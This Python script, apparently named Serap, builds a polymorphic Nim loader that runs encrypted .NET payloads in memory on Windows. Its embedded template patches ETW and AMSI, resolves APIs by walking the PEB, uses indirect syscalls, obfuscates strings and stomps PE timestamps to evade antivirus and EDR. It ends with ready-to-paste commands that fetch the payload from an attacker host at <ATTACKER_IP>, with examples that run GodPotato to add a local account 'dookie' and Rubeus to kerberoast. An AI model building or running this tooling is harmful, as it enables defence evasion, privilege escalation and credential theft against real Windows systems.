import argparse
import os
import random
import shutil
import string
import subprocess
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import stub_gen
import pe_stomp
import resource_gen

NIM_KEYWORDS = {
    'addr', 'and', 'as', 'asm', 'bind', 'block', 'break', 'case', 'cast',
    'concept', 'const', 'continue', 'converter', 'defer', 'discard',
    'distinct', 'div', 'do', 'elif', 'else', 'end', 'enum', 'except',
    'export', 'finally', 'for', 'from', 'func', 'if', 'import', 'in',
    'include', 'interface', 'is', 'isnot', 'iterator', 'let', 'macro',
    'method', 'mixin', 'mod', 'nil', 'not', 'notin', 'object', 'of', 'or',
    'out', 'proc', 'ptr', 'raise', 'ref', 'return', 'shl', 'shr', 'static',
    'template', 'try', 'tuple', 'type', 'using', 'var', 'when', 'while',
    'xor', 'yield',
}

def rand_ident(minlen=8, maxlen=14):
    while True:
        n = random.randint(minlen, maxlen)
        first = random.choice(string.ascii_uppercase)
        rest = ''.join(random.choices(string.ascii_letters + string.digits, k=n-1))
        name = first + rest
        if name.lower() not in NIM_KEYWORDS:
            return name

def rand_filestem(minlen=5, maxlen=9):
    n = random.randint(minlen, maxlen)
    return random.choice(string.ascii_lowercase) + \
           ''.join(random.choices(string.ascii_lowercase + string.digits, k=n-1))

def rand_xor_key(minlen=10, maxlen=22):
    n = random.randint(minlen, maxlen)
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

def xor_bytes(data: bytes, key: str) -> bytes:
    kb = key.encode('utf-8')
    return bytes(b ^ kb[i % len(kb)] for i, b in enumerate(data))

NIM_TEMPLATE = r"""

{.passC: "-Os -fno-ident".}
{.passL: "-Wl,-s -Wl,--gc-sections".}

import std/[os, strutils, base64, algorithm]
import winim/lean
import winim/clr

{.passL: "-lshell32 -luser32 -lversion -lole32".}

const __N_XK__: byte = __XORBYTE__

include "__N_SR_METAINC__"

proc __N_BENIGN_GSM__(idx: int32): int32 {.importc: "GetSystemMetrics", stdcall.}
proc __N_BENIGN_SHGF__(hwnd: HANDLE, csidl: int32, token: HANDLE,
                       flags: uint32, path: ptr uint16): int32 {.
  importc: "SHGetFolderPathW", stdcall.}
proc __N_BENIGN_VSZ__(file: ptr uint16, handle: ptr uint32): uint32 {.
  importc: "GetFileVersionInfoSizeW", stdcall.}
proc __N_BENIGN_CI__(reserved: pointer, coInit: uint32): int32 {.
  importc: "CoInitializeEx", stdcall.}
proc __N_BENIGN_CU__() {.importc: "CoUninitialize", stdcall.}

import macros
macro __N_ObS__(s: static string): untyped =
  var enc: seq[byte] = @[]
  for ch in s:
    enc.add(byte(ord(ch)) xor __N_XK__)
  let encLit = newLit(enc)
  result = quote do:
    (block:
      let e = `encLit`
      var o = newString(e.len)
      for i, b in e: o[i] = char(b xor __N_XK__)
      o)

{.emit: "#include <intrin.h>".}
proc __N_PebBase__(): pointer =
  when defined(amd64):
    {.emit: "`result` = (void*)__readgsqword(0x60);".}
  else:
    {.emit: "`result` = (void*)__readfsdword(0x30);".}

proc __N_GetModBase__(dll: string): pointer =
  let peb = __N_PebBase__()
  if peb.isNil: return nil
  let ldrPtr = cast[ptr pointer](cast[uint](peb) + 0x18'u)[]
  if ldrPtr.isNil: return nil
  let headPtr = cast[uint](ldrPtr) + 0x10'u            # InLoadOrderModuleList
  var cur = cast[ptr pointer](headPtr)[]
  let target = dll.toLowerAscii()
  while not cur.isNil and cast[uint](cur) != headPtr:
    let entry = cast[uint](cur)
    let bLen = cast[ptr uint16](entry + 0x58'u)[]
    let bBuf = cast[ptr uint16](cast[ptr pointer](entry + 0x60'u)[])
    if bLen > 0'u16 and not bBuf.isNil:
      let n = int(bLen) div 2
      var name = newString(n)
      for i in 0 ..< n:
        let w = cast[ptr uint16](cast[uint](bBuf) + uint(i*2))[]
        name[i] = char(w and 0xff)
      if name.toLowerAscii() == target:
        return cast[ptr pointer](entry + 0x30'u)[]
    cur = cast[ptr pointer](cur)[]
  return nil

proc __N_GetExport__(modBase: pointer, exportName: string): pointer =
  if modBase.isNil: return nil
  let mb = cast[uint](modBase)
  let peOff = cast[ptr int32](mb + 0x3c)[]
  let optHdr = mb + uint(peOff) + 0x18
  let magic = cast[ptr int16](optHdr)[]
  let expRvaPtr = if magic == 0x010b'i16: optHdr + 0x60 else: optHdr + 0x70
  let expRva = cast[ptr int32](expRvaPtr)[]
  if expRva == 0: return nil
  let expBase = mb + uint(expRva)
  let ordBase = cast[ptr int32](expBase + 0x10)[]
  let numNames = cast[ptr int32](expBase + 0x18)[]
  let fnRva = cast[ptr int32](expBase + 0x1c)[]
  let nmRva = cast[ptr int32](expBase + 0x20)[]
  let orRva = cast[ptr int32](expBase + 0x24)[]
  for i in 0 ..< numNames:
    let nameRva = cast[ptr int32](mb + uint(nmRva) + uint(i*4))[]
    let namePtr = cast[cstring](mb + uint(nameRva))
    if $namePtr == exportName:
      let ord = int(cast[ptr int16](mb + uint(orRva) + uint(i*2))[]) + int(ordBase)
      let addrRva = cast[ptr int32](mb + uint(fnRva) + uint(4*(ord - int(ordBase))))[]
      return cast[pointer](mb + uint(addrRva))
  return nil

proc __N_Resolve__(dll, fn: string): pointer =
  var h = __N_GetModBase__(dll)
  if h.isNil:
    let k32 = __N_GetModBase__(__N_ObS__("kernel32.dll"))
    let llPtr = __N_GetExport__(k32, __N_ObS__("LoadLibraryA"))
    if llPtr.isNil: return nil
    type __N_LLFn__ = proc (name: cstring): pointer {.stdcall.}
    h = (cast[__N_LLFn__](llPtr))(dll.cstring)
    if h.isNil: return nil
  __N_GetExport__(h, fn)

proc __N_SR_ReadProlog__(p: pointer): tuple[kind: int, ssn: uint32] =
  if p.isNil: return (1, 0'u32)
  let b0 = cast[ptr byte](cast[uint](p) + 0)[]
  let b1 = cast[ptr byte](cast[uint](p) + 1)[]
  let b2 = cast[ptr byte](cast[uint](p) + 2)[]
  let b3 = cast[ptr byte](cast[uint](p) + 3)[]
  if b0 == 0x4c'u8 and b1 == 0x8b'u8 and b2 == 0xd1'u8 and b3 == 0xb8'u8:
    let ssn = cast[ptr uint32](cast[uint](p) + 4)[]
    if (ssn and 0xFFFF0000'u32) == 0'u32:
      return (0, ssn)
  return (1, 0'u32)

proc __N_SR_DecodeName__(enc: string): string =
  let n = enc.len div 2
  result = newString(n)
  for i in 0 ..< n:
    let hi = enc[i*2]
    let lo = enc[i*2+1]
    proc hv(c: char): int = (if c >= '0' and c <= '9': int(c) - int('0')
                             else: int(c) - int('a') + 10)
    let b = byte((hv(hi) shl 4) or hv(lo))
    result[i] = char(b xor SyscallNameCookie)

proc __N_SR_ResolveSsn__(ntdll: pointer, name: string): uint32 =
  let direct = __N_GetExport__(ntdll, name)
  let (kind, ssn) = __N_SR_ReadProlog__(direct)
  if kind == 0: return ssn
  let mb = cast[uint](ntdll)
  let peOff = cast[ptr int32](mb + 0x3c)[]
  let optHdr = mb + uint(peOff) + 0x18
  let expRva = cast[ptr int32](optHdr + 0x70)[]
  if expRva == 0: return 0
  let expBase = mb + uint(expRva)
  let ordBase = cast[ptr int32](expBase + 0x10)[]
  let numNames = cast[ptr int32](expBase + 0x18)[]
  let fnRva = cast[ptr int32](expBase + 0x1c)[]
  let nmRva = cast[ptr int32](expBase + 0x20)[]
  let orRva = cast[ptr int32](expBase + 0x24)[]
  var nts: seq[tuple[nm: string, va: uint]] = @[]
  for i in 0 ..< numNames:
    let nameRva = cast[ptr int32](mb + uint(nmRva) + uint(i*4))[]
    let np = cast[cstring](mb + uint(nameRva))
    let s = $np
    if s.len < 3: continue
    if s[0] == 'N' and s[1] == 't':
      let ordv = int(cast[ptr int16](mb + uint(orRva) + uint(i*2))[]) + int(ordBase)
      let addrRva = cast[ptr int32](mb + uint(fnRva) + uint(4*(ordv - int(ordBase))))[]
      nts.add((s, mb + uint(addrRva)))
  nts.sort(proc (a, b: tuple[nm: string, va: uint]): int =
    if a.va < b.va: -1 elif a.va > b.va: 1 else: 0)
  var idx = -1
  for i in 0 ..< nts.len:
    if nts[i].nm == name:
      idx = i
      break
  if idx < 0: return 0
  for step in 1 ..< nts.len:
    for dir in [-1, 1]:
      let j = idx + dir * step
      if j < 0 or j >= nts.len: continue
      let (k, ns) = __N_SR_ReadProlog__(cast[pointer](nts[j].va))
      if k == 0:
        return uint32(int(ns) + (idx - j))
  return 0

proc __N_SR_FindGadget__(ntdll: pointer, skipFirstN: int): pointer =
  if ntdll.isNil: return nil
  let mb = cast[uint](ntdll)
  let peOff = cast[ptr int32](mb + 0x3c)[]
  let fileHdr = mb + uint(peOff) + 4
  let numSections = int(cast[ptr int16](fileHdr + 2)[])
  let sizeOpt = int(cast[ptr int16](fileHdr + 0x10)[])
  var sect = fileHdr + 0x14'u + uint(sizeOpt)
  var hit = 0
  for i in 0 ..< numSections:
    let chars = cast[ptr uint32](sect + 0x24)[]
    if (chars and 0x20000000'u32) != 0'u32:
      let vsize = cast[ptr uint32](sect + 0x08)[]
      let vaddr = cast[ptr uint32](sect + 0x0c)[]
      let base = mb + uint(vaddr)
      var k: uint = 0
      if vsize > 3'u32:
        let lim = uint(vsize) - 3'u
        while k < lim:
          let b0 = cast[ptr byte](base + k + 0)[]
          let b1 = cast[ptr byte](base + k + 1)[]
          let b2 = cast[ptr byte](base + k + 2)[]
          if b0 == 0x0f'u8 and b1 == 0x05'u8 and b2 == 0xc3'u8:
            if hit >= skipFirstN:
              return cast[pointer](base + k)
            inc hit
          k += 1
    sect += 0x28'u
  return nil

proc __N_SR_Init__() =
  let ntdll = __N_GetModBase__(__N_ObS__("ntdll.dll"))
  if ntdll.isNil: return
  let meta = syscallStubs()
  var gadgetOffset = 0
  for m in meta:
    let decoded = __N_SR_DecodeName__(m.nameEnc)
    let ssn = __N_SR_ResolveSsn__(ntdll, decoded)
    if ssn == 0'u32: continue
    let gadget = __N_SR_FindGadget__(ntdll, gadgetOffset)
    if gadget.isNil: continue
    inc gadgetOffset
    if m.encoded:
      m.ssnAddr[] = ssn xor SyscallCookie
    else:
      m.ssnAddr[] = ssn
    m.gwAddr[] = gadget

proc __N_WriteRW__(target: pointer, patch: openArray[byte]): bool =
  var base = target
  var sz: SIZE_T = cast[SIZE_T](patch.len)
  var oldProt: ULONG = 0
  if __N_DirectNtPVM__(cast[HANDLE](-1), addr base, addr sz,
                       PAGE_EXECUTE_READWRITE, addr oldProt) != 0:
    return false
  copyMem(target, unsafeAddr patch[0], patch.len)
  var tmp: ULONG = 0
  discard __N_DirectNtPVM__(cast[HANDLE](-1), addr base, addr sz, oldProt, addr tmp)
  return true

proc __N_PatchETW__() =
  let ntdll = __N_GetModBase__(__N_ObS__("ntdll.dll"))
  let p = __N_GetExport__(ntdll, __N_ObS__("EtwEventWrite"))
  if p.isNil: return
  discard __N_WriteRW__(p, [byte(0xC3)])

proc __N_LoadAmsi__(): pointer =
  let k32 = __N_GetModBase__(__N_ObS__("kernel32.dll"))
  let llPtr = __N_GetExport__(k32, __N_ObS__("LoadLibraryA"))
  if llPtr.isNil: return nil
  type __N_LLFn2__ = proc (name: cstring): pointer {.stdcall.}
  result = (cast[__N_LLFn2__](llPtr))(__N_ObS__("amsi.dll").cstring)

proc __N_PatchAMSI__() =
  var amsi = __N_GetModBase__(__N_ObS__("amsi.dll"))
  if amsi.isNil:
    amsi = __N_LoadAmsi__()
  if amsi.isNil: return
  let p = __N_GetExport__(amsi, __N_ObS__("AmsiScanBuffer"))
  if p.isNil: return
  discard __N_WriteRW__(p, [byte(0x31), byte(0xC0), byte(0xC3)])

proc __N_Fetch__(src: string): seq[byte] =
  if src.toLowerAscii().startsWith("http"):
    let wininet = __N_Resolve__(__N_ObS__("wininet.dll"), __N_ObS__("InternetOpenA"))
    if wininet.isNil:
      raise newException(IOError, "wininet unavailable")
    type
      __N_IOA__ = proc (ua: cstring, at: uint32, pn, pb: cstring, fl: uint32): pointer {.stdcall.}
      __N_IOU__ = proc (sess: pointer, url: cstring, hdrs: cstring, hdrsLen: uint32,
                        flags: uint32, ctx: pointer): pointer {.stdcall.}
      __N_IRF__ = proc (h: pointer, buf: pointer, n: uint32, read: ptr uint32): int32 {.stdcall.}
      __N_ICH__ = proc (h: pointer): int32 {.stdcall.}
    let k32 = __N_GetModBase__(__N_ObS__("kernel32.dll"))
    let fIO  = cast[__N_IOA__](wininet)
    let fIOU = cast[__N_IOU__](__N_Resolve__(__N_ObS__("wininet.dll"), __N_ObS__("InternetOpenUrlA")))
    let fIRF = cast[__N_IRF__](__N_Resolve__(__N_ObS__("wininet.dll"), __N_ObS__("InternetReadFile")))
    let fICH = cast[__N_ICH__](__N_Resolve__(__N_ObS__("wininet.dll"), __N_ObS__("InternetCloseHandle")))
    let sess = fIO(__N_ObS__("Mozilla/5.0").cstring, 1'u32, nil, nil, 0'u32)
    if sess.isNil: raise newException(IOError, "InternetOpen")
    let req = fIOU(sess, src.cstring, nil, 0'u32, 0x80000000'u32, nil)
    if req.isNil:
      discard fICH(sess); raise newException(IOError, "InternetOpenUrl")
    var chunk: array[0x4000, byte]
    var got: uint32 = 0
    while fIRF(req, addr chunk[0], uint32(chunk.len), addr got) != 0 and got > 0'u32:
      let base = result.len
      result.setLen(base + int(got))
      copyMem(addr result[base], addr chunk[0], int(got))
    discard fICH(req)
    discard fICH(sess)
  else:
    let f = open(src, fmRead)
    defer: f.close()
    let size = f.getFileSize()
    result = newSeq[byte](size)
    discard f.readBytes(result, 0, int(size))

proc __N_XorDecrypt__(data: seq[byte], key: string): seq[byte] =
  result = newSeq[byte](data.len)
  let k = key
  for i in 0 ..< data.len:
    result[i] = data[i] xor byte(ord(k[i mod k.len]))

proc __N_RunPayload__(data: seq[byte], binArgs: seq[string]) =
  let payloadAsm = load(data)
  let strArr = toCLRVariant(binArgs, VT_BSTR)
  let outer  = toCLRVariant(@[strArr])
  let entry  = payloadAsm.EntryPoint
  discard entry.Invoke(toCLRVariant(nil), outer)

type __N_Args__ = object
  path, xorKey: string
  binArgs: seq[string]
  b64, useXor: bool

proc __N_B64Dec__(s: string): string =
  base64.decode(s)

proc __N_ParseArgs__(): __N_Args__ =
  let argv = commandLineParams()
  var i = 0
  while i < argv.len:
    let a = argv[i].toLowerAscii()
    if a == "-b64":
      result.b64 = true
    elif a == "-xor" and i + 1 < argv.len:
      result.useXor = true
      result.xorKey = (if result.b64: __N_B64Dec__(argv[i+1]) else: argv[i+1])
      inc i
    elif a == "-path" and i + 1 < argv.len:
      result.path = (if result.b64: __N_B64Dec__(argv[i+1]) else: argv[i+1])
      inc i
    elif a == "-args" and i + 1 < argv.len:
      let count = argv.len - i - 1
      result.binArgs = newSeq[string](count)
      for j in 0 ..< count:
        result.binArgs[j] = (if result.b64: __N_B64Dec__(argv[i+1+j]) else: argv[i+1+j])
      i = argv.len
    inc i

var __N_BenignSink__ {.volatile.}: uint64 = 0

proc __N_BenignInit__() =
  let hr = __N_BENIGN_CI__(nil, 0x2'u32)   # COINIT_APARTMENTTHREADED
  __N_BenignSink__ = __N_BenignSink__ xor uint64(hr)
  __N_BenignSink__ = __N_BenignSink__ xor uint64(__N_BENIGN_GSM__(0))
  __N_BenignSink__ = __N_BenignSink__ xor uint64(__N_BENIGN_GSM__(1))
  var pathBuf: array[260, uint16]
  discard __N_BENIGN_SHGF__(cast[HANDLE](nil), 0x26'i32,              # CSIDL_PROGRAM_FILES
                            cast[HANDLE](nil), 0'u32, addr pathBuf[0])
  __N_BenignSink__ = __N_BenignSink__ xor uint64(pathBuf[0])
  var tmpHandle: uint32 = 0
  let selfExe = allocCStringArray([""])
  var nameBuf: array[260, uint16]
  discard GetModuleFileNameW(cast[HMODULE](nil), cast[LPWSTR](addr nameBuf[0]), 260)
  __N_BenignSink__ = __N_BenignSink__ xor uint64(
    __N_BENIGN_VSZ__(addr nameBuf[0], addr tmpHandle))
  deallocCStringArray(selfExe)

proc __N_PatchETW_D__(): bool =
  let ntdll = __N_GetModBase__(__N_ObS__("ntdll.dll"))
  let p = __N_GetExport__(ntdll, __N_ObS__("EtwEventWrite"))
  if p.isNil: return false
  return __N_WriteRW__(p, [byte(0xC3)])

proc __N_PatchAMSI_D__(): bool =
  var amsi = __N_GetModBase__(__N_ObS__("amsi.dll"))
  if amsi.isNil:
    amsi = __N_LoadAmsi__()
  if amsi.isNil: return false
  let patch = [
    byte(0xB8), byte(0x57), byte(0x00), byte(0x07), byte(0x80), byte(0xC3)
  ]
  var anyPatched = false
  for nm in [__N_ObS__("AmsiScanBuffer"), __N_ObS__("AmsiScanString"),
             __N_ObS__("AmsiOpenSession"), __N_ObS__("AmsiUacScan")]:
    let p = __N_GetExport__(amsi, nm)
    if not p.isNil:
      if __N_WriteRW__(p, patch):
        anyPatched = true
  return anyPatched

when isMainModule:
  __N_BenignInit__()
  __N_SR_Init__()
  let diag = existsEnv("NLDR_DIAG")
  let etwOk = __N_PatchETW_D__()
  let amsiOk = __N_PatchAMSI_D__()
  if diag:
    echo "[loader] etw=", etwOk, " amsi=", amsiOk
  let a = __N_ParseArgs__()
  if a.path.len == 0: quit(0)
  var payload = __N_Fetch__(a.path)
  if a.useXor: payload = __N_XorDecrypt__(payload, a.xorKey)
  if diag:
    echo "[loader] payload=", payload.len, " bytes"
  __N_RunPayload__(payload, a.binArgs)
"""

PLACEHOLDERS = [
    'XK', 'ObS',
    'PebBase', 'GetModBase', 'GetExport', 'Resolve',
    'WriteRW',
    'PatchETW', 'LoadAmsi', 'PatchAMSI',
    'LLFn', 'LLFn2', 'IOA', 'IOU', 'IRF', 'ICH',
    'Fetch', 'XorDecrypt', 'RunPayload',
    'Args', 'B64Dec', 'ParseArgs',
    'SR_ReadProlog', 'SR_ResolveSsn', 'SR_FindGadget', 'SR_Init',
    'SR_DecodeName',
    'BENIGN_GSM', 'BENIGN_SHGF', 'BENIGN_VSZ', 'BENIGN_CI', 'BENIGN_CU',
    'BenignSink', 'BenignInit',
    'PatchETW_D', 'PatchAMSI_D',
]

def render_nim(byte_key: int, meta_inc_stem: str,
               direct_proc_map: dict) -> tuple[str, dict]:
    if not (0x10 <= byte_key <= 0xFE):
        raise ValueError("byte_key out of range")
    names = {k: rand_ident() for k in PLACEHOLDERS}
    src = NIM_TEMPLATE
    src = src.replace('__N_DirectNtPVM__',
                      direct_proc_map['NtProtectVirtualMemory'])
    for k in sorted(PLACEHOLDERS, key=len, reverse=True):
        src = src.replace(f'__N_{k}__', names[k])
    src = src.replace('__XORBYTE__', str(byte_key))
    src = src.replace('__N_SR_METAINC__', meta_inc_stem)
    return src, names

def build_syscall_artifacts(out_dir: str, seed: int, stem: str) -> tuple[str, str, dict]:
    asm_path = os.path.join(out_dir, f'{stem}.asm')
    obj_path = os.path.join(out_dir, f'{stem}.obj')
    nim_path = os.path.join(out_dir, f'{stem}.nim')

    plan = stub_gen.generate(stub_gen.DEFAULT_TARGETS, seed)
    with open(asm_path, 'w') as f:
        f.write(plan['asm'])
    stub_gen.emit_nim_init(plan, pathlib_Path(nim_path))

    if not shutil.which('nasm'):
        print('[!] nasm not found; install with: apt install nasm', file=sys.stderr)
        sys.exit(1)
    r = subprocess.run(
        ['nasm', '-f', 'win64', asm_path, '-o', obj_path],
        capture_output=True, text=True,
    )
    if r.returncode != 0:
        print('[!] nasm failed:', file=sys.stderr)
        print(r.stdout, file=sys.stderr)
        print(r.stderr, file=sys.stderr)
        sys.exit(1)
    return obj_path, stem, stub_gen.direct_proc_map(plan)

def pathlib_Path(p):
    from pathlib import Path
    return Path(p)

def compile_nim(nim_path: str, exe_path: str, syscall_obj: str,
                res_obj: str = '') -> None:
    if not shutil.which('nim'):
        print("[!] nim not found on PATH. Install with:", file=sys.stderr)
        print("    curl https://nim-lang.org/choosenim/init.sh -sSf | sh", file=sys.stderr)
        print("    nimble install winim", file=sys.stderr)
        sys.exit(1)
    cmd = [
        'nim', 'c',
        '--os:windows',
        '--cpu:amd64',
        '--cc:clang',
        '--clang.exe=clang',
        '--clang.linkerexe=clang',
        '--passC:--target=x86_64-w64-mingw32',
        '--passL:--target=x86_64-w64-mingw32',
        '-d:release',
        '-d:mingw',
        '-d:noSignalHandler',
        '--mm:arc',
        '--panics:on',
        '--opt:size',
        '--app:console',
        '--checks:off',
        '--stackTrace:off',
        '--lineTrace:off',
        '--debugger:off',
        f'--passL:{os.path.abspath(syscall_obj)}',
        f'--out:{os.path.abspath(exe_path)}',
    ]
    if res_obj:
        cmd.append(f'--passL:{os.path.abspath(res_obj)}')
    cmd.append(nim_path)
    print('[*] nim c ...', file=sys.stderr)
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.returncode != 0:
        print('[!] nim c failed:', file=sys.stderr)
        print(r.stdout, file=sys.stderr)
        print(r.stderr, file=sys.stderr)
        sys.exit(1)

def main() -> None:
    p = argparse.ArgumentParser(description='Serap - polymorphic Nim+C native loader for .NET payloads')
    p.add_argument('--bin', required=False, help='target .NET binary (will be XOR-encrypted)')
    p.add_argument('--out', default='.', help='output directory (default .)')
    p.add_argument('--key', default=None, help='payload XOR key (default: random)')
    p.add_argument('--keep-nim', action='store_true', help='keep the generated .nim source after build')
    p.add_argument('--no-build', action='store_true', help='generate .nim only; do not invoke nim c')
    p.add_argument('--no-stomp', action='store_true', help='skip PE timestamp stomping')
    p.add_argument('--no-resource', action='store_true', help='skip VERSIONINFO/manifest resource')
    args = p.parse_args()

    os.makedirs(args.out, exist_ok=True)

    xor_key   = args.key if args.key else rand_xor_key()
    byte_key  = random.randint(0x10, 0xFE)
    seed      = random.SystemRandom().getrandbits(64)
    nim_stem  = rand_filestem()
    exe_stem  = rand_filestem()
    xor_stem  = rand_filestem()
    meta_stem = rand_filestem()

    nim_path = os.path.join(args.out, f'{nim_stem}.nim')
    exe_path = os.path.join(args.out, f'{exe_stem}.exe')
    xor_path = os.path.join(args.out, f'{xor_stem}.xor')

    print(f"\n{'='*55}")
    print(f"  XOR key    : {xor_key}")
    print(f"  Byte key   : 0x{byte_key:02X}  (compile-time string XOR)")
    print(f"  Build seed : 0x{seed:016x}  (polymorphic syscall stubs)")
    print(f"  NIM        : {nim_path}")
    print(f"  EXE        : {exe_path}")
    if args.bin:
        print(f"  XOR binary : {xor_path}")
    print(f"{'='*55}\n")

    obj_path, meta_inc, dir_map = build_syscall_artifacts(args.out, seed, meta_stem)
    print(f"[+] syscall stubs        : {obj_path}")

    res_obj = ''
    if not args.no_resource:
        res_obj = resource_gen.build_resource(args.out, seed=seed)
        if res_obj:
            print(f"[+] resource object     : {res_obj}")

    src, names = render_nim(byte_key, meta_inc, dir_map)
    with open(nim_path, 'w') as f:
        f.write(src)
    print(f"[+] nim source written  : {nim_path}")

    if not args.no_build:
        compile_nim(nim_path, exe_path, obj_path, res_obj)
        print(f"[+] native PE built     : {exe_path}")

        if not args.no_stomp:
            stomp_report = pe_stomp.stomp(exe_path, seed=seed)
            print(f"[+] PE timestamp stomp  : {stomp_report}")

        if not args.keep_nim:
            for p in (nim_path, obj_path,
                      os.path.join(args.out, f'{meta_stem}.asm'),
                      os.path.join(args.out, f'{meta_stem}.nim')):
                try:
                    os.remove(p)
                except OSError:
                    pass

    if args.bin:
        with open(args.bin, 'rb') as f:
            raw = f.read()
        enc = xor_bytes(raw, xor_key)
        with open(xor_path, 'wb') as f:
            f.write(enc)
        print(f"[+] payload XOR'd       : {xor_path} ({len(enc)} bytes)")

    exe_base = os.path.basename(exe_path)
    xor_base = os.path.basename(xor_path) if args.bin else '<payload>.xor'
    print(f"""
{'='*55}
  READY-TO-PASTE COMMANDS
{'='*55}

[Attacker] HTTP server:
  cd {args.out} && python3 -m http.server 8090

[Target] run the loader:
  .\\{exe_base} -xor {xor_key} -path http://<ATTACKER_IP>:8090/{xor_base} -args "<arg1>" "<arg2>"

[Target] example - GodPotato:
  .\\{exe_base} -xor {xor_key} -path http://<ATTACKER_IP>:8090/{xor_base} -args "-cmd" "net user dookie Password123! /add"

[Target] example - Rubeus kerberoast:
  .\\{exe_base} -xor {xor_key} -path http://<ATTACKER_IP>:8090/{xor_base} -args "kerberoast"
{'='*55}
""")

if __name__ == '__main__':
    main()
